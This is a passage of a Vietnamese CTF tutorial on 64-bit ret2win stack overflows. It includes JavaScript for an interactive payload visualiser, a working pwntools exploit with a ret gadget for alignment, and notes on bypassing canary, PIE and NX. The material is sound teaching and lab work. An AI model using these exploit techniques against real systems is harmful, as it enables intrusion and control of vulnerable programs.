      verdict.title = 'Đã đè saved RBP nhưng chưa chạm saved RIP';
      verdict.body = 'Payload dài ' + bytes.length + ' byte, dừng trước offset ' + layout.rip +
        '. Saved RBP bị đổi thành ' + rbpSlot.hex + ' nhưng return address vẫn nguyên. Chưa kiểm soát được ' +
        'RIP; khi main trả về libc có thể dùng RBP đã hỏng và crash, nhưng không phải do điều khiển RIP.';
      rowRbp.classList.add('warn');
    } else if (!ripFull) {
      verdict.kind = 'warn';
      verdict.title = 'Ghi đè một phần saved RIP';
      verdict.body = 'Mới có ' + ripSlot.count + '/8 byte của saved RIP bị thay, các byte còn lại vẫn là ' +
        'địa chỉ gốc. Giá trị hiện tại: ' + ripSlot.hex + '. Partial overwrite có thể dùng để nhảy lệch ' +
        'trong cùng vùng code, nhưng ở đây thường chỉ crash.';
      rowRip.classList.add('warn');
    } else if (winMatches) {
      verdict.kind = 'warn';
      verdict.title = 'RIP = win() nhưng sai stack alignment';
      verdict.body = 'saved RIP = 0x4011b9. main ret thẳng vào win() làm RSP % 16 = 0 tại entry của win, ' +
        'trong khi ABI cần RSP % 16 = 8. system() bên trong thường crash ở movaps. Thêm một ret gadget ' +
        '(0x40101a) trước win() để lệch RSP thêm 8 byte.';
      rowRip.classList.add('warn');
    } else if (retMatches) {
      if (nextSlot.full && nextSlot.hex === WIN_HEX) {
        verdict.kind = 'good';
        verdict.title = 'ret gadget → win(): đúng alignment';
        verdict.body = 'main ret → ret gadget 0x40101a → win 0x4011b9. Tại entry của win, RSP % 16 = 8 đúng ABI, ' +
          'system("cat /flag.txt") chạy rồi exit(0) thoát sạch. Đây là payload hoàn chỉnh.';
        rowRip.classList.add('good');
      } else if (nextSlot.full) {
        verdict.kind = 'bad';
        verdict.title = 'ret gadget → địa chỉ không phải win()';
        verdict.body = 'ret gadget tiêu thêm 8 byte rồi nhảy tới ' + nextSlot.hex + '. Địa chỉ này không phải ' +
          'win() (0x4011b9) nên sẽ SIGSEGV.';
        rowRip.classList.add('bad');
      } else {
        verdict.kind = 'warn';
        verdict.title = 'RIP = ret gadget nhưng thiếu địa chỉ kế tiếp';
        verdict.body = 'Sau ret gadget cần thêm 8 byte p64(win) = b9 11 40 00 00 00 00 00 ở offset ' +
          (layout.rip + 8) + '.';
        rowRip.classList.add('warn');
      }
    } else {
      verdict.kind = 'bad';
      verdict.title = ripSlot.hex === '0x4141414141414141'
        ? 'SIGSEGV với RIP = 0x4141414141414141'
        : 'SIGSEGV với RIP = ' + ripSlot.hex;
      verdict.body = 'ret nạp saved RIP thành ' + ripSlot.hex + ' và nhảy tới địa chỉ không hợp lệ. ' +
        'Offset tới saved RIP là ' + layout.rip + '.';
      rowRip.classList.add('bad');
    }

    var stats = [];
    stats.push('<div><strong>' + bytes.length + '</strong> byte payload</div>');
    stats.push('<div>offset saved RIP: <strong>' + layout.rip + '</strong> (0x' + hx(layout.rip) + ')</div>');
    stats.push('<div>saved RBP: <code>' + (rbpSlot.count === 0 ? 'chưa đổi' : rbpSlot.hex) + '</code></div>');
    stats.push('<div>saved RIP: <code>' + (ripSlot.count === 0 ? 'chưa đổi' : ripSlot.hex) + '</code></div>');
    if (canaryOn) {
      stats.push('<div>canary: <code>' + (canaryOk ? 'còn nguyên' : 'ĐÃ BỊ SỬA') + '</code></div>');
    }
    if (bytes.length > layout.rip + 8) {
      stats.push('<div>byte nằm sau saved RIP (vùng caller stack / chỗ cho ret gadget): <strong>' +
        (bytes.length - layout.rip - 8) + '</strong> byte</div>');
    }
    statsEl.innerHTML = stats.join('');

    verdictEl.className = 'sbo-verdict ' + verdict.kind;
    verdictEl.innerHTML = '<div class="sbo-verdict-title">' + verdict.title + '</div>' +
      '<div class="sbo-verdict-body">' + verdict.body + '</div>';
  }

  function handleInput() {
    var res = mode === 'hex' ? parseHex(input.value) : parseAscii(input.value);
    if (res.error) {
      errEl.textContent = res.error;
      return;
    }
    errEl.textContent = '';
    bytes = res.bytes;
    render();
  }

  function setMode(nextMode) {
    if (mode === nextMode) return;
    mode = nextMode;
    for (var i = 0; i < modeInputs.length; ++i) {
      modeInputs[i].checked = (modeInputs[i].value === mode);
    }
    input.value = mode === 'hex' ? bytesToHex(bytes) : bytesToAscii(bytes);
    if (mode === 'ascii') bytes = parseAscii(input.value).bytes;
    errEl.textContent = '';
    render();
  }

  for (var m = 0; m < modeInputs.length; ++m) {
    modeInputs[m].addEventListener('change', function () {
      setMode(this.value);
    });
  }

  input.addEventListener('input', handleInput);
  canaryChk.addEventListener('change', render);

  var presetBtns = root.querySelectorAll('[data-preset]');
  for (var p = 0; p < presetBtns.length; ++p) {
    presetBtns[p].addEventListener('click', function () {
      var name = this.getAttribute('data-preset');
      var b = presetBytes(name);
      mode = 'hex';
      for (var j = 0; j < modeInputs.length; ++j) {
        modeInputs[j].checked = (modeInputs[j].value === 'hex');
      }
      input.value = bytesToHex(b);
      errEl.textContent = '';
      bytes = b;
      render();
    });
  }

  document.getElementById('sbo-clear').addEventListener('click', function () {
    input.value = '';
    errEl.textContent = '';
    bytes = [];
    render();
  });

  // Trạng thái ban đầu: 80 byte 'A' để thấy saved RIP bị đè bởi 0x41...
  bytes = presetBytes('a80');
  input.value = bytesToHex(bytes);
  render();
})();
</script>

## Exploit với pwntools

Đã biết offset saved RIP là 72, địa chỉ `win` là `0x4011b9`, việc còn lại là ghép payload và gửi đi.

### Payload gồm những gì?

```python
from pwn import *

elf = ELF("./chall")
context.binary = elf

win = elf.symbols["win"]                      # 0x4011b9
ret = ROP(elf).find_gadget(["ret"]).address   # 0x40101a

io = process("./chall")                       # remote: io = remote("host", 1337)
io.recvuntil(b"Ten cua ban: ")

payload  = b"A" * 64      # lấp đầy name[64]
payload += b"B" * 8       # đè saved RBP
payload += p64(ret)       # ret gadget để căn stack
payload += p64(win)       # đè saved RIP → win()

io.sendline(payload)
io.interactive()
```

| Thành phần | Offset | Độ dài | Giá trị | Ý nghĩa |
| --- | --- | --- | --- | --- |
| `b"A" * 64` | 0..63 | 64 | `0x41` lặp lại | Lấp đầy `name[64]` |
| `b"B" * 8` | 64..71 | 8 | `0x42` lặp lại | Đè saved RBP; giá trị tùy ý vì `ret` không dùng nó để tính RIP |
| `p64(ret)` | 72..79 | 8 | `0x40101a` | Gadget `ret`, tiêu thêm 8 byte để căn RSP |
| `p64(win)` | 80..87 | 8 | `0x4011b9` | Địa chỉ `win()`, được gadget `ret` nhảy tới |

Payload sau khi `p64` sẽ có dạng byte:

```text
offset 0x00: 41 41 ... (64 byte 'A')
offset 0x40: 42 42 42 42 42 42 42 42
offset 0x48: 1a 10 40 00 00 00 00 00   # 0x000000000040101a (ret)
offset 0x50: b9 11 40 00 00 00 00 00   # 0x00000000004011b9 (win)
```

`p64(x)` của pwntools đóng gói số 64-bit theo little-endian, nên `p64(0x4011b9)` cho ra đúng 8 byte `b9 11 40 00 00 00 00 00`. Payload dài 88 byte, nhỏ hơn 256 nên `read(0, name, 256)` đọc dư sức. Dùng `sendline` sẽ thêm một byte `\n` ở offset 88, rơi vào stack của hàm gọi phía trên saved RIP nên không ảnh hưởng gì.

### Luồng thực thi sau khi tràn

1. `read(0, name, 256)` copy 88 byte từ stdin vào stack bắt đầu từ `rbp - 0x40`.
2. `printf` in lời chào; vì payload chứa các byte `0x00` trong `p64(ret)` nên `%s` dừng ở đó, không in lỗi gì đáng kể.
3. `main` chạy `leave`: `mov rsp, rbp; pop rbp`. RSP trỏ vào saved RIP (`rbp + 8`), saved RBP bị pop thành `0x4242424242424242`.
4. `ret` lấy 8 byte tại offset 72 nạp vào RIP: RIP = `0x40101a` (gadget `ret`), RSP tăng thêm 8.
5. Gadget `ret` lấy tiếp 8 byte tại offset 80 nạp vào RIP: RIP = `0x4011b9` (`win`), RSP tăng thêm 8.
6. `win()` chạy `system("cat /flag.txt")`, in flag, rồi `exit(0)`.

### Vì sao phải thêm một `ret` gadget?

Nếu bỏ `p64(ret)` mà để saved RIP = `win` luôn, chương trình vẫn điều khiển được RIP nhưng thường chết trong `system()` với lỗi `SIGSEGV` ở một lệnh `movaps`.

Lý do nằm ở alignment của RSP:

| Thời điểm | RSP mod 16 |
| --- | --- |
| Vào `main` (ngay sau `call`) | 8 |
| Sau `push rbp` | 0 |
| Sau `sub rsp, 0x40` | 0 |
| Sau `leave` (`pop rbp`) | 8 |
| Sau `ret` nếu nhảy thẳng vào `win` | 0 → sai, ABI cần 8 tại entry của hàm |
| `ret` → gadget `ret` → `win` | 8 → đúng |

System V AMD64 ABI yêu cầu lúc vào hàm `RSP % 16 == 8`. Ở bước 3, sau khi `pop rbp`, RSP đang trỏ vào saved RIP và có `RSP % 16 == 8`; lệnh `ret` của `main` pop saved RIP nên RSP trở thành `0 mod 16`. Nhảy thẳng vào `win` nghĩa là `win` bắt đầu với RSP sai alignment; bên trong `win`, `system()` dùng các lệnh SSE (`movaps`) đòi hỏi địa chỉ 16-byte aligned nên crash.

Thêm một gadget `ret` (chỉ gồm một instruction `ret`, ví dụ ở `0x40101a`) vào giữa sẽ tốn thêm 8 byte trên stack, đưa `RSP % 16` về 8 khi vào `win`. Đây là lý do các write-up ret2win 64-bit hay có dòng `payload += p64(ret)` trước `p64(win)`.

Có thể tìm gadget `ret` bằng `ROPgadget` hoặc ngay trong pwntools:

```python
ret = ROP(elf).find_gadget(["ret"]).address
# hoặc: ROPgadget --binary chall | grep " : ret$"
```

### Chạy thử

Ở local chưa có `/flag.txt` nên khi chạy sẽ thấy:

```text
$ python3 solve.py
[+] Starting local process './chall': pid 1234
Ten cua ban: Xin chao, AAAAAAAA...BBBBBBBB\x1a\x10@!
cat: /flag.txt: No such file or directory
[*] Process './chall' stopped with exit code 0
```

Thấy dòng `cat: /flag.txt: No such file or directory` là `win()` đã chạy; trên remote có file flag thì dòng đó là nội dung flag. Nếu bỏ `p64(ret)` để thử, chương trình sẽ chết với `SIGSEGV` ngay khi vào `system()`.

Khi gửi remote, đổi `process("./chall")` thành:

```python
io = remote("chall.example.com", 1337)
```

Chạy local trước để chắc offset và payload đúng, sau đó mới bắn remote.

### Dùng `flat` cho gọn

pwntools có hàm `flat` tự động điền khoảng trống giữa các offset:

```python
payload = flat({72: [ret, win]})
```

`flat` sẽ lấp 72 byte đầu bằng pattern cyclic rồi ghi `ret` tại offset 72 và `win` tại offset 80. Cách viết thủ công `b"A"*64 + b"B"*8 + p64(ret) + p64(win)` dễ đọc hơn khi mới làm quen; `flat` tiện khi cần ghi nhiều mốc offset khác nhau.

## Khi challenge bật thêm bảo vệ

Challenge trong bài cố tình tắt canary và PIE để tập trung vào cơ chế tràn stack. Khi gặp challenge thật, vài lớp bảo vệ hay được bật và làm thay đổi cách khai thác:

### Stack canary

Khi build bằng `-fstack-protector-strong` (mặc định trên nhiều distro), compiler thêm một giá trị 8 byte gọi là **stack canary** vào frame:

```asm
sub rsp, 0x48                      ; name[64] giờ bắt đầu ở rbp - 0x48
mov rax, qword ptr fs:[0x28]       ; đọc canary từ thread-local storage
mov qword ptr [rbp - 0x8], rax     ; lưu canary ngay dưới saved RBP
...
mov rax, qword ptr [rbp - 0x8]
sub rax, qword ptr fs:[0x28]
je ok
call __stack_chk_fail@plt
```

Lúc đó layout đổi thành:

- `name[64]` ở `rbp - 0x48` .. `rbp - 0x9` (offset 0..63).
- canary ở `rbp - 0x8` .. `rbp - 0x1` (offset 64..71).
- saved RBP ở `rbp` (offset 72..79).
- saved RIP ở `rbp + 8` (offset 80..87).

Offset tới saved RIP tăng từ 72 lên 80, và muốn ghi tới saved RIP bắt buộc phải đi qua canary. Trước khi `leave`, hàm so sánh canary trên stack với `fs:0x28`; nếu khác sẽ gọi `__stack_chk_fail()` → in `*** stack smashing detected ***` và abort. Canary có byte thấp nhất bằng `0x00`, nên các hàm nối chuỗi như `strcpy` thường dừng ở byte `0x00` đó (terminator canary), còn `read` thì ghi đè thẳng.

Muốn vượt canary thường cần một trong các hướng: leak canary (format string, buffer over-read, ...), brute force từng byte nếu server fork, hoặc ghi đè GOT của `__stack_chk_fail`/hàm khác khi có arbitrary write. Trong demo tương tác phía trên, bật checkbox `stack canary` để thấy offset đổi thành 80 và payload cũ bị báo smash.

### PIE và ASLR

- **No PIE**: vùng `.text` luôn nạp ở `0x400000`, nên `win` cố định ở `0x4011b9`; payload không cần leak địa chỉ.
- **PIE**: địa chỉ `.text` bị random hóa theo ASLR mỗi lần chạy, `win` sẽ là `base + 0x11b9`. Cần leak một địa chỉ code (qua buffer over-read, format string, ...) rồi trừ offset để tính base, hoặc dùng partial overwrite khi địa chỉ chỉ lệch vài byte thấp.
- **ASLR** vẫn random hóa stack, libc, heap ngay cả khi binary không PIE. Ret2win trong bài không cần biết địa chỉ stack nên ASLR không cản trở.

### NX

`NX enabled` nghĩa là stack không có quyền thực thi. Nếu đặt shellcode vào `name` rồi nhảy vào địa chỉ `name` trên stack, CPU sẽ fault khi cố thực thi. Vì vậy hướng đi là nhảy vào code đã có sẵn (`win`) hoặc dựng ROP chain bằng các gadget trong binary/libc. Nếu NX tắt, có thể đặt shellcode sau saved RIP và nhảy vào buffer — khi đó vẫn cần biết địa chỉ stack (hoặc brute force).

### RELRO

Bài này Partial RELRO nên GOT vẫn ghi được một phần. Với các kỹ thuật ghi đè GOT hoặc ret2libc sau này, cần để ý Full RELRO sẽ biến GOT thành read-only sau khi dynamic linker resolve xong.

## Một số CWE cùng họ

Khi đọc CVE, advisory hoặc viết write-up, các mã CWE dưới đây hay đi kèm nhau:

| CWE | Tên | Đặc điểm nhận dạng |
| --- | --- | --- |
| CWE-121 | Stack-based Buffer Overflow | Ghi tràn biến cục bộ trên stack, đè saved RBP/canary/saved RIP (bài này) |
| CWE-122 | Heap-based Buffer Overflow | Ghi tràn vùng nhớ cấp phát bằng `malloc`/`new` trên heap |
| CWE-120 | Buffer Copy without Checking Size of Input | Copy không kiểm tra kích thước, thường là nguyên nhân gốc của CWE-121/122 |
| CWE-190 | Integer Overflow or Wraparound | Tràn số nguyên khi tính kích thước hoặc offset, dẫn tới cấp phát/kiểm tra thiếu |
| CWE-193 | Off-by-one Error | Sai lệch đúng 1 byte, ví dụ ghi `\0` vượt mảng một byte |
| CWE-134 | Use of Externally-Controlled Format String | Đưa input người dùng vào format của `printf`, `sprintf`, ... |
| CWE-416 | Use After Free | Dùng con trỏ sau khi vùng nhớ đã `free`, thường gặp trên heap |
| CWE-787 | Out-of-bounds Write | Nhóm chung cho ghi ngoài biên mảng |
| CWE-119 | Improper Restriction of Operations within the Bounds of a Memory Buffer | Nhóm cha rộng nhất của các lỗi buffer |

Với lỗi tràn stack trong bài, CWE-121 là mã sát nhất; CWE-120 mô tả hành vi copy vượt kích thước; CWE-787 mô tả việc ghi ra ngoài đối tượng `name`; còn CWE-119 là lớp phân loại chung.

## Tóm tắt quy trình

1. Chạy `file` và `checksec` để biết kiến trúc, canary, NX, PIE, RELRO.
2. Đọc source hoặc disassembly để tìm hàm nhập dữ liệu (`read`, `gets`, `fgets`, ...) và vùng đệm trên stack (`lea rax, [rbp - X]`).
3. Tính offset tới saved RIP: `X + 8`, cộng thêm 8 nếu có canary nằm giữa. Xác nhận lại bằng `cyclic` + GDB.
4. Chọn mục tiêu: nếu có hàm `win` và no PIE thì ret2win; nếu NX bật vẫn ổn vì chỉ nhảy vào code có sẵn; nếu canary bật phải tính thêm bước leak/bypass.
5. Ghép payload bằng pwntools, nhớ căn `RSP % 16 == 8` bằng `ret` gadget nếu gọi hàm libc như `system`.
6. Chạy local kiểm tra, sau đó đổi sang `remote(host, port)` để lấy flag.

## Tham khảo

- [CWE-121: Stack-based Buffer Overflow](https://cwe.mitre.org/data/definitions/121.html)
- [CWE-120: Buffer Copy without Checking Size of Input](https://cwe.mitre.org/data/definitions/120.html)
- [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)
- [System V Application Binary Interface (AMD64)](https://gitlab.com/x86-psABIs/x86-64-ABI)
- [pwntools - ELF](https://docs.pwntools.com/en/stable/elf/elf.html)
- [pwntools - ROP](https://docs.pwntools.com/en/stable/rop/rop.html)
- [ROP Emporium - ret2win](https://ropemporium.com/challenge/ret2win.html)
- [pwnable.kr - bof](https://pwnable.kr/play.php)
- [picoCTF](https://picoctf.org/)
